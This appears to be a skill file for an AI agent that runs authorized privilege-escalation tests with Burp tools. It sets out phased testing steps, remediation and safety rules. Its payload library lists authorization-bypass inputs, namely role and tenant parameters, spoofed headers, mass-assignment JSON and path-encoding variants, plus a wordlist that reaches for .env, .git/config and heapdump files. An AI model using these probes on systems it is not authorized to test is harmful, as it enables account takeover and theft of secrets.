---
skill: privilege-escalation
name: Privilege Escalation Testing (Orchestrator)
version: 1.0.0
category: authorization
severity: critical
owasp: [A01:2021]
cwe: [CWE-269, CWE-285, CWE-639]
tags: [vapt, authz, privilege-escalation, orchestrator]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, roles, test_accounts_per_role]
outputs: [findings.json, poc/, evidence/]
---

# Privilege Escalation (Orchestrator)

## Purpose
Entry point for privilege escalation and access control assessments —
maps roles, protected functions, and object ownership, then dispatches
to specialist skills. Do **not** duplicate payloads from specialists;
call them.

## Cross-references
- `52-horizontal-privilege-escalation` — cross-user / cross-object access.
- `53-vertical-privilege-escalation` — low-priv → high-priv.
- `54-missing-function-level-access-control` — endpoints lacking any authz.
- `55-insecure-direct-url-access` — URL/auth mismatch, direct object URLs.
- `56-forced-browsing` — hidden paths, directories, files.
- `57-parameter-based-authorization-bypass` — `role`, `isAdmin`, `user_id`, `tenant_id`.
- `58-multi-tenant-isolation-failure` — tenant boundary testing.
- `59-mass-assignment` — over-posting.
- `60-broken-object-property-level-authorization` — BOPLA / field-level authz.

## When to Use
- Entry point for any authz assessment.
- When roles exist (admin, user, guest, tenant, org, team).
- When objects have ownership.
- When a client says "check authorization" without specifics.

## Preconditions & Signals
- Multiple roles in the app.
- Objects owned by users (records, files, messages).
- Admin panels / privileged functions.
- Multi-tenant structure (org, tenant, workspace, account).
- Numeric/opaque object IDs in URLs or bodies.
- Bulk endpoints (JSON, GraphQL, batch).
- Hidden routes / debug endpoints.

## Agent Workflow

### Phase 0 — Inventory
1. **Enumerate roles** — admin, superadmin, user, guest, support,
   auditor, tenant admin, tenant member, etc. Confirm via UI, API,
   JWT claims, or documentation.
2. **Obtain test accounts per role** — at least one account per role
   (provided by client).
3. **Enumerate all endpoints** via `get_sitemap` + `get_proxy_history`.
4. **Classify each endpoint**:
   - Public (no auth)
   - AuthN-only (any logged-in user)
   - Role-restricted (admin/support/etc.)
   - Object-restricted (owned by user)
   - Tenant-restricted (scoped to org)
   - Field-restricted (some properties privileged)
5. **Identify object ownership model** — direct object reference
   (ID in URL), indirect (UUID), token-based (scope claim).
6. **Identify role model** — RBAC, ABAC, ReBAC, ACL.
7. **Capture the auth/authz flow** — every `401`/`403` response, every
   redirect, every role check.

### Phase 1 — Horizontal (cross-user)
8. **Same-role cross-object** — login as user A, request user B's
   object by ID. Cross-ref `52-horizontal-privilege-escalation`.
9. **Same-role cross-object via API** — same as above on `/api/...`.
10. **Cross-object via GraphQL** — query/mutate another user's object.
11. **Cross-object via batch / bulk endpoints** — submit many object
    IDs in one request; check if partial authz.
12. **Cross-object via WebSocket** — send another user's object ID in
    WS message.

### Phase 2 — Vertical (role escalation)
13. **Low-priv → high-priv endpoint** — login as user, call admin
    endpoint. Cross-ref `53-vertical-privilege-escalation`.
14. **Low-priv → high-priv via object ID** — admin's object accessible
    to user.
15. **Role change via profile update** — `PUT /me {"role":"admin"}`.
    Cross-ref `59-mass-assignment`.
16. **Role change via invitation / team feature** — invite yourself
    as admin; accept an admin invite; change invite role.
17. **Role change via signup** — sign up as admin; self-register with
    role. Cross-ref `59-mass-assignment`.
18. **Role change via JWT** — modify `role` claim. Cross-ref
    `20-weak-authentication-mechanism`.
19. **Role change via cookie** — modify `role` cookie.
20. **Role change via header** — `X-Role: admin`. Cross-ref
    `20-weak-authentication-mechanism`.

### Phase 3 — Missing function-level authz
21. **Endpoint without auth check** — protected endpoint with no
    `401`/`403` check. Cross-ref `54-missing-function-level-access-control`.
22. **Method-level authz gap** — `GET` protected, `POST` not; or
    vice versa.
23. **Path variant authz gap** — `/admin` protected, `/admin/` not.
24. **API version gap** — `/api/v2/admin` protected, `/api/v1/admin`
    not.
25. **Internal-only endpoints** — `/api/internal/*`, `/api/debug/*`,
    `/api/test/*`, `/api/dev/*`, `/actuator/*`.

### Phase 4 — URL / direct object access
26. **Direct URL access** — user navigates directly to `/admin` URL
    without using UI. Cross-ref `55-insecure-direct-url-access`.
27. **Forced browsing** — brute-force hidden paths. Cross-ref
    `56-forced-browsing`.
28. **Directory listing** — `/admin/`, `/api/`, `/uploads/`.
29. **Backup / source files** — `.bak`, `.old`, `.zip`, `.tar.gz`,
    `.git/`, `.svn/`, `.env`, `.DS_Store`, `swagger.json`,
    `openapi.yaml`.
30. **Source maps** — `app.js.map`, `*.css.map`.
31. **API documentation** — `/swagger-ui.html`, `/api-docs`,
    `/openapi.json`, `/graphql` introspection.

### Phase 5 — Parameter-based authz bypass
32. **Role/flag parameters** — `?role=admin`, `?isAdmin=true`,
    `?admin=1`, `?debug=1`. Cross-ref
    `57-parameter-based-authorization-bypass`.
33. **User/object parameters** — `?user_id=1`, `?uid=admin`,
    `?account=2`. Cross-ref `57`.
34. **Tenant parameters** — `?tenant=2`, `?org=2`, `?company=2`.
    Cross-ref `58-multi-tenant-isolation-failure`.
35. **Header parameters** — `X-User-Id`, `X-Tenant-Id`, `X-Account-Id`.
36. **Body parameters** — `{"user_id": 1}`, `{"role": "admin"}`.
37. **JSON duplicate keys** — `{"role":"user","role":"admin"}`.
38. **Array pollution** — `{"role":["user","admin"]}`.
39. **Parameter pollution** — `?role=user&role=admin`.
40. **Type confusion** — `{"role": true}`, `{"isAdmin": "yes"}`.

### Phase 6 — Multi-tenant isolation
41. **Tenant parameter tampering** — change tenant ID in URL/body.
    Cross-ref `58-multi-tenant-isolation-failure`.
42. **Cross-tenant object access** — access tenant B's object as
    tenant A user.
43. **Cross-tenant listing** — does listing endpoint leak tenant B's
    objects?
44. **Cross-tenant admin** — tenant A admin accessing tenant B admin
    features.
45. **Tenant header spoofing** — `X-Tenant-Id: 2`.
46. **Tenant in subdomain** — `tenant-a.target.example` vs
    `tenant-b.target.example`.
47. **Tenant in JWT** — modify `tid`/`tenant` claim.

### Phase 7 — Mass assignment
48. **Over-posting** — add extra fields to `PUT`/`PATCH`/`POST`
    bodies. Cross-ref `59-mass-assignment`.
49. **Role escalation** — `{"role":"admin"}`, `{"isAdmin":true}`,
    `{"admin":true}`, `{"permissions":["admin"]}`.
50. **Verified flag** — `{"email_verified":true}`,
    `{"phone_verified":true}`, `{"mfa_enabled":false}`.
51. **Balance / credits** — `{"balance":999999}`,
    `{"credits":1000000}`.
52. **Ownership** — `{"owner_id": <other user>}`,
    `{"user_id": <other user>}`.
53. **Tenant** — `{"tenant_id": <other tenant>}`.

### Phase 8 — BOPLA (field-level authz)
54. **Field-level read** — does API return fields the caller
    shouldn't see (`password_hash`, `ssn`, `internal_notes`,
    `admin_notes`, `cost_price`, `margin`)? Cross-ref
    `60-broken-object-property-level-authorization`.
55. **Field-level write** — can caller update restricted fields?
56. **Field-level via include / expand** — `?include=password_hash`,
    `?fields=*`, `?expand=all`.
57. **Field-level via GraphQL** — query restricted fields directly.
58. **Field-level via JSON:API** — `?include=user.password_hash`.
59. **Field-level via OData** — `$select=password_hash`.

### Phase 9 — Consolidate
60. **Deduplicate** findings across phases.
61. **Prioritize** — critical: full admin takeover; high: cross-tenant
    data access; medium: field disclosure.
62. **Write `findings.json`**, `poc/`, `evidence/`.

## Payload Library (quick-reference)

**Role parameters**
```
?role=admin
?role=administrator
?isAdmin=true
?is_admin=1
?admin=true
?admin=1
?superuser=true
?debug=true
?internal=true
?user_type=admin
?access_level=admin
?privilege=admin
```

**User/object parameters**
```
?user_id=1
?user_id=admin
?uid=1
?account=1
?account_id=1
?owner=1
?owner_id=1
?id=1
?object_id=1
```

**Tenant parameters**
```
?tenant=2
?tenant_id=2
?org=2
?org_id=2
?company=2
?workspace=2
?team=2
?account_id=2
```

**Header parameters**
```
X-User-Id: 1
X-User: admin
X-Role: admin
X-Admin: true
X-Tenant-Id: 2
X-Org-Id: 2
X-Account-Id: 2
X-Forwarded-User: admin
```

**JSON over-posting**
```json
{"role":"admin"}
{"isAdmin":true}
{"is_admin":1}
{"admin":true}
{"permissions":["admin","superuser"]}
{"access_level":"admin"}
{"email_verified":true}
{"phone_verified":true}
{"mfa_enabled":false}
{"balance":999999}
{"credits":1000000}
{"owner_id":1}
{"user_id":1}
{"tenant_id":2}
{"org_id":2}
{"created_at":"1970-01-01T00:00:00Z"}
{"deleted_at":null}
{"is_active":true}
{"is_staff":true}
{"is_superuser":true}
```

**JSON duplicate keys**
```json
{"role":"user","role":"admin"}
{"isAdmin":false,"isAdmin":true}
```

**Array pollution**
```json
{"role":["user","admin"]}
{"user_id":[1,2,3]}
{"tenant_id":[2,3]}
```

**Parameter pollution**
```
?role=user&role=admin
?isAdmin=false&isAdmin=true
?user_id=1&user_id=2
```

**Type confusion**
```json
{"role": true}
{"isAdmin": "yes"}
{"isAdmin": "1"}
{"isAdmin": 1}
{"role": ["admin"]}
{"role": {"$ne": "user"}}
```

**Method bypass**
```
GET  /admin/users
POST /admin/users
PUT  /admin/users
PATCH /admin/users
DELETE /admin/users
HEAD /admin/users
OPTIONS /admin/users
```

**Path variants**
```
/admin
/admin/
/./admin
/Admin
/ADMIN
/%2e/admin
/%2fadmin
/admin/..;/admin
//admin
/admin?
/admin#
/admin/.
/admin%00
/admin;foo=bar
/admin.json
```

**Field-level probes**
```
?fields=*
?fields=password_hash,ssn
?include=password_hash
?include=*
?expand=all
?expand=user.password_hash
?select=*
?select=password_hash
$select=password_hash
$expand=*
```

**Forced browsing wordlist**
```
/admin
/administrator
/admin/login
/admin/dashboard
/api/admin
/api/v1/admin
/api/v2/admin
/api/internal
/api/debug
/api/test
/api/dev
/internal
/debug
/test
/dev
/staging
/console
/actuator
/actuator/env
/actuator/health
/actuator/metrics
/actuator/heapdump
/swagger-ui.html
/swagger.json
/api-docs
/openapi.json
/.env
/.git/config
/backup
/backup.zip
/db.sql
/app.bak
/config.php.bak
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Role-restricted endpoint accessible by low-priv | Vertical escalation confirmed |
| Another user's object accessible | Horizontal escalation confirmed |
| Endpoint accessible without auth | Missing function-level authz |
| Direct URL access succeeds where UI blocked | Direct URL access issue |
| Hidden path accessible | Forced browsing confirmed |
| Role parameter changes authz | Parameter-based bypass confirmed |
| Cross-tenant object accessible | Multi-tenant isolation failure |
| Over-posting modifies restricted field | Mass assignment confirmed |
| API returns restricted field | BOPLA confirmed |

## False Positives
- Endpoint is genuinely public.
- Resource is genuinely shared.
- UI-only restriction not intended as security boundary (still report
  as defense-in-depth gap).
- WAF blocks the probe.
- Response returns `200` but the field value is `null`/empty.
- Response returns `200` but the data is from the caller's own scope
  (test by comparing to expected).

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate endpoints, roles,
  and object references.
- `send_http1_request` / `send_http2_request` for each probe.
- `set_active_editor_contents` for Repeater; combine with Intruder
  for ID enumeration.
- Maintain separate cookie jars per role for horizontal/vertical tests.
- For mass assignment, send JSON bodies with over-posting and diff
  responses vs baseline.
- For forced browsing, use Intruder via `set_active_editor_contents`
  + `set_task_execution_engine_state` (if available) with a wordlist.

## Reporting
Per finding: endpoint, role context, payload, request/response,
object accessed, field disclosed, impact, CVSS. Cross-reference
specialist skill.

## Remediation
- Enforce authz centrally in middleware; deny by default.
- Check authz on every request — both function-level and object-level.
- Validate object ownership on every access (row-level check).
- Validate role on every privileged function.
- Validate tenant on every query (row-level tenant filter).
- Never trust client-provided role/user/tenant IDs.
- Use allowlists for mass-assignment fields.
- Serialise responses with explicit field allowlists.
- Enforce field-level authz per role.
- Remove debug/internal endpoints from production.
- Canonicalise paths; deny by default.
- Consistent error responses.
- Log and alert on authz failures.

## Safety & Rules
- Authorized scope only.
- Use test accounts per role (provided by client).
- Do not access real user data; stop at proof.
- Do not modify real user records.
- Do not exfiltrate real data.
- Do not escalate beyond the role required for proof.
- Clean up test artifacts.
- Log every request.

## References
- OWASP ASVS V4 (Access Control)
- OWASP Top 10 A01:2021
- CWE-269 / CWE-285 / CWE-639
- OWASP WSTG: "Authorization Testing"
- PortSwigger: "Access control" and "IDOR"